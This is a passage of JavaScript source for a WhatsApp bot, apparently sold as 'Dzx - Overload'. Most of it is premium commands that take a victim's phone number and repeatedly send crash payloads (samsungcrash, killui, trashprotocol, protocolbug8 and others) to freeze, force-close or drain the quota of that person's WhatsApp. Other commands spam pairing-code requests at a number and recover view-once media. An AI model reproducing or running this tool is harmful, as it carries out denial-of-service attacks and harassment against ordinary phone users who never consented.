if (!text) return m.reply(`\`Example:\` : ${prefix+command} 628���`);
target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
m.reply(`bug ${prefix+command} successfully sent to the destination number. *minimum 5 minute pause*`); 
          for (let i = 0; i < 35; i++) {
            await protocolbug5(target);
            await sleep(1500);
            await VampPrivateBlank(target);
            await CosmoUisystem(target);
            await protocolbug5(target);
            await sleep(1500);
            await UiScorpio(target);
            await bulldozer2 (target);
            await mentionSw(target);
            await killui(target);
            await paktzyBlank(target);
}
    }
  
break;
//======================
case "dzxdozer": {
    
if (!isPremium) return m.reply('Khusus Premium');
    
if (!text) return m.reply(`\`Example:\` : ${prefix+command} 628×××`);
target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
m.reply(`bug ${prefix+command} successfully sent to the destination number. *minimum 5 minute pause*`); 
          for (let i = 0; i < 20; i++) {
            await dayzxdozer(target);
}
    }
  
break;
case "dzxforclose": {
    
if (!isPremium) return m.reply('Khusus Premium');
    
if (!text) return m.reply(`\`Example:\` : ${prefix+command} 628×××`);
target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
m.reply(`bug ${prefix+command} successfully sent to the destination number. *minimum 5 minute pause*`); 
          for (let i = 0; i < 20; i++) {
            await dayzxForclose(target);
}
    }
  
break;
case "dzxsamsung": {
    
if (!isPremium) return m.reply('Khusus Premium');
    
if (!text) return m.reply(`\`Example:\` : ${prefix+command} 628×××`);
target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
m.reply(`bug ${prefix+command} successfully sent to the destination number. *minimum 5 minute pause*`); 
          for (let i = 0; i < 35; i++) {
            await samsungcrash(target);
            await samsungcrash(target);
            await samsungcrash (target);
            await sleep(1500);
}
    }
  
break;
case "dzxproto7": {
    
if (!isPremium) return m.reply('Khusus Premium');
    
if (!text) return m.reply(`\`Example:\` : ${prefix+command} 628×××`);
target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
m.reply(`bug ${prefix+command} successfully sent to the destination number. *minimum 5 minute pause*`); 
          for (let i = 0; i < 35; i++) {
            await Protocol7(target);
            await protocolbug71(target, true);
            await Protocol7(target);
            await protocolbug71(target, true);
            await sleep(1500);
}
    }
  
break;
        
case 'dzxproto8': {

    if (!isPremium) return m.reply("*Access Denied: Premium Users Only!*");

    if (!q) return m.reply(`Example Usage:\n .${command} 62xx / @tag`);

    let jidx = q.replace(/[^0-9]/g, "");

    let isTarget = `${jidx}@s.whatsapp.net`;

    exreply(`*Success! ${command} sent to ${isTarget}*`);

    

    // Parameter

    await protocolbug8(isTarget, true);

    

    console.log(chalk.red.bold("Loop Finished! All messages are processed."));

    break;

  }


//======================
case "invis-hard": {
    
if (!isPremium) return m.reply('Khusus Premium');  
    
if (!text) return m.reply(`\`Example:\` : ${prefix+command} 628���`);
target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
m.reply(`bug ${prefix+command} successfully sent to the destination number. *minimum 5 minute pause*`); 
          for (let i = 0; i < 35; i++) {
            await dayzxDelayInvis(target);
            await xatanicaldelayv2(target);
            await sleep(1500);
            await xatanicaldelayv2(target);
            await FolwareFunction(target);
            await sleep(2000);
            await trashprotocol(target);
            await trashprotocol(target);
            await sleep(1500);
            await trashprotocol(target);
            await bulldozer2 (target);
            await sleep(1500);
            await bulldozer2 (target);
            await protocolbug6(target);
            await protocolbug5v2(target);
            await mentionSw(target);
            await InvisHard(target);
            await fetchDataWithDelay(target);
            await NewCrash(target);
            await TrashDevice(target);
            await bulldozer(target);
            await DevilsProtocolV2(target, true)
}
    }
  
break;
//======================
case "ownermenu": case"dev": {
rikz.sendMessage(m.chat, { react: { text: "🪛", key: m.key } });

let teks = `
*👋 こんにちは、Script ${m.pushName} へようこそ。スクリプトを賢く使用してください。*

➤  ｢ 𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐒𝐈 𝐁𝐎𝐓 ｣ 
𖥂 → Name Bot : Dzx - Overload
𖥂→ Version : 2.0 Gen 1
𖥂 → Creator : Dayzx Official
𖥂 → Action : https://ẉ.ceo/DayzxOfficial
𖥂 → TypeScript : button
𖥂 → Status : Vip!

╭─❍ *OWNER MENU*
│ ▢ .𝚊𝚍𝚍𝚙𝚛𝚎𝚖
│ ▢ .𝚍𝚎𝚕𝚙𝚛𝚎𝚖,
│ ▢ .𝚙𝚞𝚋𝚕𝚒𝚌
│ ▢ .𝚜𝚎𝚕𝚏
│ ▢ .𝚊𝚍𝚍𝚊𝚔𝚜𝚎𝚜𝚐𝚌
│ ▢ .𝚍𝚎𝚕𝚊𝚔𝚜𝚎𝚜𝚐𝚌
│ ▢ .𝚕𝚒𝚜𝚝𝚊𝚔𝚜𝚎𝚜𝚐𝚌
│ ▢ .𝚊𝚍𝚍𝚌𝚊𝚜𝚎
│ ▢ .𝚐𝚎𝚝𝚌𝚊𝚜𝚎
│ ▢ .𝚋𝚛𝚊𝚝
│ ▢ .𝚋𝚛𝚊𝚝𝚟𝚒𝚍
│ ▢ .𝚛𝚟𝚘
│ ▢ .𝚌𝚎𝚔𝚒𝚍𝚌𝚑
╰────────────── 
ヂ 𝙳𝚊𝚢𝚣𝚡 𝙾𝚏𝚏𝚒𝚌𝚒𝚊𝚕
`;
rikz.sendMessage(m.chat, {
  image: { url: "https://files.catbox.moe/udj1a7.jpg" },
  caption: teks,
  footer: "Developer Dayzx Official",
  contextInfo: {
        mentionedJid: [m.sender],
        forwardingScore: 9999999,
        isForwarded: true,
        "externalAdReply": {
            "showAdAttribution": true,
            "containsAutoReply": true,
            "title": `Dzx - Overload V2 Gen1`,
            "body": `© Dayzx Official🩸`,
            "previewType": "PHOTO",
            "thumbnailUrl": `https://github.com/dayzxofficial050809`,
           "thumbnailUrl": "https://files.catbox.moe/udj1a7.jpg"
            
        }
    },
 buttons: [
     {
    buttonId: ".bugmenu", 
    buttonText: { 
      displayText: '𝐁𝐮𝐠 𝐌𝐞𝐧𝐮' 
    }
  }, {
    buttonId: ".menu", 
    buttonText: {
      displayText: "Kembali"
    }
  },
     {
    buttonId: ".owner", 
    buttonText: {
      displayText: "Nomor Owner"
    }
  }
],
  viewOnce: true,
  headerType: 6
}, { quoted: m })
}
                break 
case 'public': {
if (!isCreator) return m.reply(mess.owner) 
if (rikz.public === true) return m.reply("Dari tadi udh public njr🤓");
rikz.public = true
m.reply(mess.succes)
}
break
//======================
case 'self': {
if (!isCreator) return m.reply(mess.owner) 
if (rikz.public === false) return m.reply("Dari tadi udh self njr🤓");
rikz.public = false
m.reply(mess.succes)
}
break
//======================
case "menu": case"dayzx": {
rikz.sendMessage(m.chat, { react: { text: "🩸", key: m.key } });

let teks = `
*👋 こんにちは、Script ${m.pushName} へようこそ。スクリプトを賢く使用してください。*

➤  ｢ 𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐒𝐈 𝐁𝐎𝐓 ｣ 
𖥂 → Name Bot : Dzx - Overload
𖥂→ Version : 2.0 Gen 1
𖥂 → Creator : Dayzx Official
𖥂 → Action : https://ẉ.ceo/DayzxOfficial
𖥂 → TypeScript : button
𖥂 → Status : Vip!

╭─❍ *LIST MENU*
│ ▢ .𝚋𝚞𝚐𝚖𝚎𝚗𝚞
│ ▢ .𝚘𝚠𝚗𝚎𝚛𝚖𝚎𝚗𝚞
╰────────────── 
ヂ 𝙳𝚊𝚢𝚣𝚡 𝙾𝚏𝚏𝚒𝚌𝚒𝚊𝚕
`;
rikz.sendMessage(m.chat, {
  image: { url: "https://files.catbox.moe/udj1a7.jpg" },
  caption: teks,
  footer: "Developer Dayzx Official",
  contextInfo: {
        mentionedJid: [m.sender],
        forwardingScore: 9999999,
        isForwarded: true,
        "externalAdReply": {
            "showAdAttribution": true,
            "containsAutoReply": true,
            "title": `Dzx - Overload V2 Gen1`,
            "body": `© Dayzx Official🩸`,
            "previewType": "PHOTO",
            "thumbnailUrl": `https://github.com/dayzxofficial050809`,
           "thumbnailUrl": "https://files.catbox.moe/udj1a7.jpg"
            
        }
    },
 buttons: [
     {
    buttonId: ".bugmenu", 
    buttonText: { 
      displayText: '𝐁𝐮𝐠 𝐌𝐞𝐧𝐮' 
    }
  }, {
    buttonId: ".menu", 
    buttonText: {
      displayText: "Kembali"
    }
  },
     {
    buttonId: ".ownermenu", 
    buttonText: {
      displayText: "Menu Owner"
    }
  }
],
  viewOnce: true,
  headerType: 6
}, { quoted: m })
}
                break 

//======================
case "bugmenu": {
let itsmenu = `
*👋 こんにちは、Script ${m.pushName} へようこそ。スクリプトを賢く使用してください。*

➤  ｢ 𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐒𝐈 𝐁𝐎𝐓 ｣ 
𖥂 → Name Bot : Dzx - Overload
𖥂→ Version : 2.0 Gen 1
𖥂 → Creator : Dayzx Official
𖥂 → Action : https://ẉ.ceo/DayzxOfficial
𖥂 → TypeScript : button
𖥂 → Status : Vip!

╭─❍ *Menu Bug Delay*
│ ▢ .dzxdelay 62xxx
│ ▢ .dzxdozer 62xxx
│ ▢ .dzxproto7 62xxx
│ ▢ .dzxproto8 62xxx
│ ▢ .𝚍𝚣𝚡𝚍𝚞𝚛𝚊𝚝𝚒𝚘𝚗𝚜
╰──────────────

╭─❍ *Menu Bug Pilihan*
│ ▢ .dayzx-ultimate 62xxx
╰──────────────

╭─❍ *Menu Bug Spam*
│ ▢ .dzxui 62xxx
│ ▢ .dzxforceip 62xxx
│ ▢ .dzxforcebeta 62xxx
│ ▢ .dzxsamsung 62xxx
│ ▢ .dzxforclose 62xxx
╰──────────────

╭─❍ *Menu Bug Group / Bug Ch*
│ ▢ .delaygroup link gb/id
│ ▢ .blankgroup link gb/id
│ ▢ .forcech link ch/id
│ ▢ .crashch link ch/id
╰──────────────
╭─❍ *Untuk Menghapus Bug*
│ ▢ .clearbug 62xxx
╰──────────────
ヂ 𝙳𝚊𝚢𝚣𝚡 𝙾𝚏𝚏𝚒𝚌𝚒𝚊𝚕`;

rikz.sendMessage(m.chat, {
  image: { url: "https://files.catbox.moe/udj1a7.jpg" },
  caption: itsmenu, // FIXED
  footer: "Developer Dayzx Official",
  contextInfo: {
    mentionedJid: [m.sender],
    forwardingScore: 9999999,
    isForwarded: true,
    externalAdReply: {
      showAdAttribution: true,
      containsAutoReply: true,
      title: `Dzx - Overload V2 Gen1`,
      body: `© Dayzx Official🩸`,
      previewType: "PHOTO",
      thumbnailUrl: "https://files.catbox.moe/udj1a7.jpg"
    }
  },
  buttons: [
    { buttonId: ".owner", buttonText: { displayText: '𝐊𝐨𝐧𝐭𝐚𝐤 𝐎𝐰𝐧𝐞𝐫' } },
    { buttonId: ".menu", buttonText: { displayText: "Kembali" } },
    { buttonId: ".script", buttonText: { displayText: "𝐁𝐮𝐲 𝐒𝐜𝐫𝐢𝐩𝐭" } }
  ],
  viewOnce: true,
  headerType: 6
}, { quoted: m })
}
break;


//======================
case "addprem": {
if (!isCreator) return m.reply(mess.owner);
if (!text) return m.reply("❌ Example: /addprem (nomor)");
let user = text.replace(/[^\d]/g, "");
addPremiumUser(user, 30);
m.reply(`✅ Added Premium:\n• ${user} (30 days)`)}
break;
//======================
case "delprem": {
if (!isCreator) return m.reply(mess.owner);
if (!text) return m.reply("❌ Example: /delprem (nomor)");
let user = text.replace(/[^\d]/g, ""); 
let removed = delPremiumUser(user);
m.reply(removed ? `✅ Removed Premium:\n• ${user}` : "❌ User tidak ditemukan")}
break;

case 'dayzx-ultimate': {
 rikz.sendMessage(m.chat, { react: { text: "💢", key: m.key } });

 if (!isPremium) return  m.reply("*You are not a Premium User*");
 if (!q) return  m.reply("Example Usage:\n .dayzx-ultimate 62xx / @tag");

 let org = q.replace(/[^0-9]/g, "");
 if (org.startsWith('0')) {
     return  m.reply(`The number starts with '0'. Replace it with the country code number.\n\nExample: .dayzx-ultimatev2 62 xxx-xxxx-xxxx`);
 }

 let pepec = `${org}@s.whatsapp.net`;

 rikz.sendMessage(m.chat, {
  caption: "🩸𝐃͠𝐚̻𝐲͢𝐳ͯ𝐱̻ 𝐎͠𝐟̻𝐟͢𝐢͜𝐜ͯ𝐢̻𝐚̻𝐥-𝐈ͯ𝐃",
  video: { 
    url: 'https://files.catbox.moe/udj1a7.jpg', 
    gifPlayback: true 
  },
  footer: "Đⱬӿ - ØvɇⱤⱡø₳đ Gen 1 Vvip",
  buttons: [
     { 
       buttonId: `.script`, 
       buttonText: { displayText: 'Buy Script' }, 
       type: 1,
       viewOnce: true
     },
     { 
       buttonId: '.owner', 
       buttonText: { displayText: 'owner' }, 
       type: 1,
       viewOnce: true
     },
     { 
       buttonId: '.h kontol', 
       buttonText: { displayText: 'Ping' }, 
       type: 4, 
       nativeFlowInfo: {
         name: 'single_select', 
         paramsJson: `{
           "title": "Are you ready?̰̜͉͔̽͢",
           "sections": [
             {
               "title": "© DayzxOfficial",
               "highlight_label": "",
               "rows": [
                 {
                   "header": "𝐔𝐢 𝐒𝐘𝐒𝐓𝐄𝐌",
                   "title": "Send Bug Ui",
                   "description": "Not Work All Device",
                   "id": ".dzxui ${pepec}"
                 },
                 {
                   "header": "𝐃𝐞𝐥𝐚𝐲 𝐇𝐚𝐫𝐝",
                   "title": "Send Bug Delay Invis X Quota",
                   "description": "invis 100%",
                   "id": ".invis-hard ${pepec}"
                 },
                 {
                   "header": "𝐅𝐫𝐞𝐞𝐳𝐞 𝐀𝐧𝐝𝐫𝐨𝐢𝐝 𝐇𝐚𝐫𝐝",
                   "title": "Send Bug Freeze Home",
                   "description": "Freeze Home + Chat",
                   "id": ".delaynew ${pepec}"
                 },
                 {
                   "header": "𝐀𝐭𝐭𝐚𝐜𝐤 𝐁𝐞𝐭𝐚",
                   "title": "Send Bug Forclose Beta",
                   "description": "Attack Beta",
                   "id": ".fcbeta ${pepec}"
                 },
                 {
                   "header": "𝐅𝐨𝐫𝐜𝐥𝐨𝐬𝐞 𝐈𝐧𝐯𝐢𝐬 𝐂𝐡",
                   "title": "All Member Force Whatsapp",
                   "description": "",
                   "id": ".killch ${pepec}"
                 },
                 {
                   "header": "𝐂𝐫𝐚𝐬𝐡 𝐇𝐚𝐫𝐝 𝐒𝐚𝐦𝐬𝐮𝐧𝐠",
                   "title": "Send Bug Crash Samsung",
                   "description": "Samsung Crash Only",
                   "id": ".dzxsamsung ${pepec}"
                 },
                 {
                   "header": "𝐒𝐩𝐚𝐦 𝐏𝐚𝐢𝐫𝐢𝐧𝐠 𝐁𝐨𝐭",
                   "title": "Send Spam Pairing",
                   "description": "Spam Pairing",
                   "id": ".spampairing ${pepec}"
                 },
                 {
                   "header": "𝐅𝐨𝐫𝐜𝐥𝐨𝐬𝐞 𝐀𝐥𝐥 𝐖𝐡𝐚𝐭𝐬𝐚𝐩𝐩",
                   "title": "For Close whatsapp",
                   "description": "Forclose Invis",
                   "id": ".dzxforclose ${pepec}"
                 },
                 {
                   "header": "𝐅𝐨𝐫𝐜𝐞 𝐂𝐥𝐨𝐬𝐞 𝐈𝐩𝐡𝐨𝐧𝐞",
                   "title": "Forclose Ios",
                   "description": "Fc For Device Ios",
                   "id": ".fcios ${pepec}"
                 }
               ]
             }
           ]
         }`
       },
       viewOnce: true
     }
   ],
   headerType: 1,
   viewOnce: true
 }, { quoted: m });
}
break;


//======================
case "penyedot-kuota": {
    
if (!isPremium) return m.reply('Khusus Premium');
    
if (!text) return m.reply(`\`Example:\` : ${prefix+command} 628×××`);
target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
m.reply(`bug ${prefix+command} successfully sent to the destination number. *minimum 5 minute pause*`); 
          for (let i = 0; i < 35; i++) {
            await bulldozer(target);
            await sleep(1500);
            await bulldozer(target);
           
}
    }
  
break;
//======================
//case reactch
  case "spamreactch": {

if (!isPremium) return m.reply('Khusus Premium');

if (!text) return m.reply(".spamreactch linkpesan 😂")

if (!args[0] || !args[1]) return m.reply("Wrong Format")

if (!args[0].includes("https://whatsapp.com/channel/")) return m.reply("Link tautan tidak valid")

let result = args[0].split('/')[4]

let serverId = args[0].split('/')[5]

let res = await rikz.newsletterMetadata("invite", result)

await rikz.newsletterReactMessage(res.id, serverId, args[1])

m.reply(`Berhasil mengirim reaction ${args[1]} ke dalam channel ${res.name}`)

}

break      
//case spam pair
//======================
case 'spampairing': {
  if (!isPremium) return m.reply('Khusus Premium');
  if (!text) return m.reply(`*Example:* ${prefix + command} +628xxxxxx|150`);
  m.reply('proses...');
  let [peenis, pepekk = "200"] = text.split("|");
  let target = peenis.replace(/[^0-9]/g, '').trim();
  const { default: makeWaSocket, useMultiFileAuthState, fetchLatestBaileysVersion } = require('@whiskeysockets/baileys');
  const { state } = await useMultiFileAuthState('pepek');
  const { version } = await fetchLatestBaileysVersion();
  const pino = require("pino");
  const sucked = await makeWaSocket({ auth: state, version, logger: pino({ level: 'fatal' }) });
  const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));
  for (let i = 0; i < pepekk; i++) {
    await sleep(1500);
    let prc = await sucked.requestPairingCode(target);
    console.log(`_Succes Spam Pairing Code - Number : ${target} - Code : ${prc}_`);
  }
  await sleep(15000);
}
break;
case 'owner': {
    rikz.sendMessage(m.chat, { react: { text: "👤", key: m.key } });

    let menu = `
*👋 Hi ${m.pushName} Ini Adalah Owner Dzx - Overload. Mohon Jangan Spam!!*
    `;

    let msg = generateWAMessageFromContent(m.chat, {
        viewOnceMessage: {
            message: {
                messageContextInfo: {
                    deviceListMetadata: {},
                    deviceListMetadataVersion: 2
                },
                interactiveMessage: proto.Message.InteractiveMessage.create({
                    contextInfo: {
                        mentionedJid: [m.sender],
                        isForwarded: true,
                        forwardedNewsletterMessageInfo: {
                            newsletterName: `Channel Dayzx Official`,
                            newsletterJid: "1203634172881399@newsletter",
                            serverMessageId: 143
                        },
                        businessMessageForwardInfo: {
                            businessOwnerJid: await rikz.decodeJid(rikz.user.id)
                        }
                    },
                    body: proto.Message.InteractiveMessage.Body.create({
                        text: menu
                    }),
                    footer: proto.Message.InteractiveMessage.Footer.create({
                        text: "𝐃͠𝐚̻𝐲͢𝐳ͯ𝐱̻ 𝐎͠𝐟̻𝐟͢𝐢͜𝐜ͯ𝐢̻𝐚̻𝐥"
                    }),
                    nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                        buttons: [
                            {
                                name: "cta_url",
                                buttonParamsJson: JSON.stringify({
                                    display_text: "ᴏᴡɴᴇʀ",
                                    url: "https://wa.me/628882355930",
                                    merchant_url: "https://wa.me/628882355930"
                                })
                            },
                            {
                                name: "cta_url",
                                buttonParamsJson: JSON.stringify({
                                    display_text: "Saluran Developer",
                                    url: "https://whatsapp.com/channel/0029Vb4mdpCHDymFEKsWI2r/989",
                                    merchant_url: "https://wa.me/6282122680598"
                                })
                            }
                        ]
                    })
                })
            }
        }
    }, {});

    await rikz.relayMessage(msg.key.remoteJid, msg.message, {
        messageId: msg.key.id
    });
}
break;

case 'script': case 'sc': {
let buy = `
*\`▧ 「 SCRIPT DZX - OVERLOAD」\`*
╭────────────────━
┃友 *\`MAU BELI SC INI?\`*
┃
┃- *DZX - OVERLOAD Gen 1 Vvip?*
┃
┃友 *Chat 1 : wa.me/6282122680598*
┃友 *Telegram : https://t.me/DayzxOfficial1*
╰────────────────━`
rikz.relayMessage(m.chat, {
 requestPaymentMessage: {
 currencyCodeIso4217: 'IDR',
 amount1000: 50000000,
 requestFrom: `@${m.sender.split('@')}`,
 noteMessage: {
 extendedTextMessage: {
 text: buy,
 contextInfo: {
 externalAdReply: {
 showAdAttribution: true
 }}}}}}, {})
}
break;

case 'clearbug': {
if (!isCreator) return m.reply(" Khusus Premium ")
if (!q) return m.reply(`Example:\n ${prefix + command} 62xxxx`)
target = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : q.replace(/[^0-9]/g,'')+"@s.whatsapp.net"
rikz.sendMessage(target, {text: `Bug Cleared  \n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\na\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n`})
m.reply("Done Clear Bug Bang Dayzx")
}
break           
case "brat": {
          if (!text) return Reply(`*\`ᴄᴏɴᴛᴏʜ ᴘᴇɴɢɢᴜɴᴀᴀɴ\`*:\n${prefix+command} halo suki`) 
                                               try {
                                                       await rikz.sendMessage(m.chat, { react: { text: "⏳", key: m.key } });
                                                               const url = `https://api.siputzx.my.id/api/m/brat?text=${encodeURIComponent(text)}&isVideo=false`;
                                                                       const response = await axios.get(url, { responseType: "arraybuffer" });
                                                                               const sticker = new Sticker(response.data, {
                                                                                           pack: "Stiker By",
                                                                                                       author: "Dayzx Official",
                                                                                                                   type: "image/png",
                                                                                                                           });
                                                                                                                                   const stikerBuffer = await sticker.toBuffer();
                                                                                                                                           await rikz.sendMessage(m.chat, { sticker: stikerBuffer }, { quoted: m });
                                                                                                                                               } catch (err) {
                                                                                                                                                       console.error("Error:", err);
                                                                                                                                                               await rikz.sendMessage(m.chat, {
                                                                                                                                                                           text: "Maaf, terjadi kesalahan saat mencoba membuat stiker brat. Coba lagi nanti.",
                                                                                                                                                                                   }, { quoted: m });
                                                                                                                                                                                       }
                                                                                                                                                                                      
                                                                                                                                                                                      }
                                                                                          break 
                                                                     
case "getcase": {
if (!isCreator) return m.reply(mess.owner)
if (!text) return m.reply(example("menu"))
const getcase = (cases) => {
return "case "+`\"${cases}\"`+fs.readFileSync('./system/whatsapp.js').toString().split('case \"'+cases+'\"')[1].split("break")[0]+"break"
}
try {
m.reply(`${getcase(text)}`)
} catch (e) {
return m.reply(`Case *${text}* Tidak Ditemukan`)
}
}
break  


break
case 'addcase': {
 if (!isCreator) return m.reply('lu sapa asu')
 if (!text) return m.reply('Mana case nya');
    const fs = require('fs');
const namaFile = 'whatsapp.js';
const caseBaru = `${text}`;
fs.readFile(namaFile, 'utf8', (err, data) => {
    if (err) {
        console.error('Terjadi kesalahan saat membaca file:', err);
        return;
    }
    const posisiAwalGimage = data.indexOf("case 'addcase':");

    if (posisiAwalGimage !== -1) {
        const kodeBaruLengkap = data.slice(0, posisiAwalGimage) + '\n' + caseBaru + '\n' + data.slice(posisiAwalGimage);
        fs.writeFile(namaFile, kodeBaruLengkap, 'utf8', (err) => {
            if (err) {
                m.reply('Terjadi kesalahan saat menulis file:', err);
            } else {
                m.reply('Case baru berhasil ditambahkan.');
            }
        });
    } else {
        m.reply('Tidak dapat menambahkan case dalam file.');
    }
});

}
break
case "bratvid": {
          if (!text) return m.reply(`*\`ᴄᴏɴᴛᴏʜ ᴘᴇɴɢɢᴜɴᴀᴀɴ\`*:\n${prefix+command} halo suki`) 
                                               try {
                                                       await rikz.sendMessage(m.chat, { react: { text: "⏳", key: m.key } });
                                                               const url = `https://api.siputzx.my.id/api/m/brat?text=${encodeURIComponent(text)}&isVideo=true`;
                                                                       const response = await axios.get(url, { responseType: "arraybuffer" });
                                                                               const sticker = new Sticker(response.data, {
                                                                                           pack: "Stiker By",
                                                                                                       author: "Dayzx Developer",
                                                                                                                   type: "image/png",
                                                                                                                           });
                                                                                                                                   const stikerBuffer = await sticker.toBuffer();
                                                                                                                                           await rikz.sendMessage(m.chat, { sticker: stikerBuffer }, { quoted: m });
                                                                                                                                               } catch (err) {
                                                                                                                                                       console.error("Error:", err);
                                                                                                                                                               await rikz.sendMessage(m.chat, {
                                                                                                                                                                           text: "Maaf, terjadi kesalahan saat mencoba membuat stiker brat. Coba lagi nanti.",
                                                                                                                                                                                   }, { quoted: m });
                                                                                                                                                                                       }
                                                                                                                                                                                      
                                                                                                                                                                                      }                                                                                   
break
case "rvo":
case "readvo":
case 'readviewonce':
case 'readviewoncemessage': {
  if (!m.quoted) return ReplyMulti("Reply to an image/video that you want to view");
  if (m.quoted.mtype !== "viewOnceMessageV2" && m.quoted.mtype !== "viewOnceMessage") 
    return ReplyMulti("This is not a view-once message.");

  let msg = m.quoted.message;
  let type = Object.keys(msg)[0];

  if (!["imageMessage", "videoMessage"].includes(type)) {
    return ReplyMulti("The quoted message is not an image or video.");
  }

  // Download media content
  let media = await downloadContentFromMessage(msg[type], type === "imageMessage" ? "image" : "video");

  let bufferArray = [];
  for await (const chunk of media) {
    bufferArray.push(chunk);
  }
  let buffer = Buffer.concat(bufferArray);

  // Send media according to type (image or video)
  if (type === "videoMessage") {
    await rikz.sendMessage(m.chat, { video: buffer, caption: msg[type].caption || "" });
  } else if (type === "imageMessage") {
    await rikz.sendMessage(m.chat, { image: buffer, caption: msg[type].caption || "" });
  }
  await rikz.sendMessage(m.chat, { react: { text: '✅', key: m.key } }); 
}
break
case "addakses": case "addaksesgc": {
if (!isCreator) return m.reply(mess.owner)
if (!m.isGroup) return m.reply(mess.group)
const input = m.chat
if (reseller.includes(input)) return m.reply(`Grup ini sudah di beri akses reseller panel!`)
reseller.push(input)
await fs.writeFileSync("./database/premium.json", JSON.stringify(reseller, null, 2))
m.reply(`Berhasil menambah grup reseller panel ✅`)
}
break

//~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~//

case "listakses": case "listaksesgc": {
if (reseller.length < 1) return Reply("Tidak ada user reseller")
let teks = `\n *乂 List all grup reseller panel*\n`
for (let i of reseller) {
let name = (await rikz.groupMetadata(i)).subject || "Tidak ditemukan"
teks += `\n* ${i}
* *Nama :* ${name}\n`
}
rikz.sendMessage(m.chat, {text: teks, mentions: []}, {quoted: m})
}
break

//~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~//

case "delakses": case "delaksesgc": {
if (!isCreator) return Reply(mess.owner)
if (reseller.length < 1) return m.reply("Tidak ada grup reseller panel")
if (!text) {
let list = []
for (let i of reseller) {
let name = (await rikz.groupMetadata(i)).subject || "Tidak ditemukan"
list.push({
title: `${name}`, 
description: i, 
id: `.${command} ${i}`
})
}
list.push({
title: `All Group Reseller`, 
description: "All group reseller", 
id: `.${command} all`
})
return rikz.sendMessage(m.chat, {
  buttons: [
    {
    buttonId: 'action',
    buttonText: { displayText: 'ini pesan interactiveMeta' },
    type: 4,
    nativeFlowInfo: {
        name: 'single_select',
        paramsJson: JSON.stringify({
          title: 'Pilih Server',
          sections: [
            {
              title: `List All Server`,
              rows: [...list]              
            }
          ]
        })
      }
      }
  ],
  footer: `© Created By Dayzx Official`,
  headerType: 1,
  viewOnce: true,
  text: "Pilih Salah Satu Server\n",
  contextInfo: {
   isForwarded: true, 
   mentionedJid: [m.sender, global.owner+"@s.whatsapp.net"], 
  },
}, {quoted: m})
}
let input = text
if (text == "all") {
await reseller.splice(0, reseller.length)
await fs.writeFileSync("./system/database/premium.json", JSON.stringify(reseller, null, 2))
return m.reply(`Berhasil menghapus semua grup reseller panel ✅`)
}
if (!reseller.includes(input)) return m.reply(`Grup ini bukan grup reseller panel!`)
let posi = reseller.indexOf(input)
await reseller.splice(posi, 1)
await fs.writeFileSync("./system/database/premium.json", JSON.stringify(reseller, null, 2))
m.reply(`Berhasil menghapus grup reseller panel ✅`)
}
case "cekidch": case "idch": {
if (!text) return ReplyMulti(example("linkchnya"))
if (!text.includes("https://whatsapp.com/channel/")) return ReplyMulti("Link tautan tidak valid")
let result = text.split('https://whatsapp.com/channel/')[1]
let res = await rikz.newsletterMetadata("invite", result)
let teks = `${res.id}
`
return ReplyMulti(teks)
}
break
//======================
default:
}} catch (err) {
console.log('\x1b[1;31m'+err+'\x1b[0m')}}